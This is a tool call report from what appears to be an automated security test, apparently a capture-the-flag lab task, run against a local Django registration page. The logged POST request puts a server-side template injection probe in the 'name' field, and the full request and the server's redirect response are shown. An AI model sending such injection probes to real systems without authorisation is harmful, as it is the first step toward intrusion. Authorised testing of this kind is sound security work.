# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-8
- **Identifier**: post_step1_ssti_name_with_csrf
- **Call ID**: 3IfHqqwAWXmzD0EAN3Lgphud24Q

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content-type: application/x-www-form-urlencoded
headers: |-
    Cookie: csrftoken=kwhKbcD0r6DaVRcLswHIXXcaMhC6m4gC
    Referer: http://127.0.0.1:32795/accounts/register/step1/
https: auto
method: POST
post-params: csrfmiddlewaretoken=qVApQH8IBRUTPERwnJLtqRlRmQkZN2EWAhHZRJBySNnTAlT7F5i1dEnRYXMVZWKo&name={% if 1==1 %}SSTI{% endif %}&password=SstiTest123!
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32795/accounts/register/step1/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32795/accounts/register/step1/)
[info] request packet (537 bytes):
POST /accounts/register/step1/ HTTP/1.1
Host: 127.0.0.1:32795
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Cookie: csrftoken=kwhKbcD0r6DaVRcLswHIXXcaMhC6m4gC
Referer: http://127.0.0.1:32795/accounts/register/step1/
Content-Length: 162

csrfmiddlewaretoken=qVApQH8IBRUTPERwnJLtqRlRmQkZN2EWAhHZRJBySNnTAlT7F5i1dEnRYXMVZWKo&name=%7B%25+if+1%3D%3D1+%25%7DSSTI%7B%25+endif+%25%7D&password=SstiTest123%21
[info] remote 127.0.0.1:32795 is open
[info] dns: 314ns, connect: 3.091671ms, server: 17.939049ms, total: 21.626493ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] request packet [size:537] saved to /home/djx/yakit-projects/temp/http-request-1020971344.txt
[info] response packet [size:479] saved to /home/djx/yakit-projects/temp/http-response-2514425373.txt
[info] response packet (479 bytes):
HTTP/1.1 302 Found
Date: Thu, 03 Dec 2026 04:01:36 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
Location: /accounts/register/step2/
X-Frame-Options: DENY
Vary: Cookie
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Set-Cookie:  sessionid=4w0no10bpf7s2k5f2chx5lxd89gotjqc; expires=Thu, 03 Dec 2026 04:01:36 GMT; HttpOnly; Max-Age=1209600; Path=/; SameSite=Lax
Content-Length: 0


``````````

## STDERR

(empty)
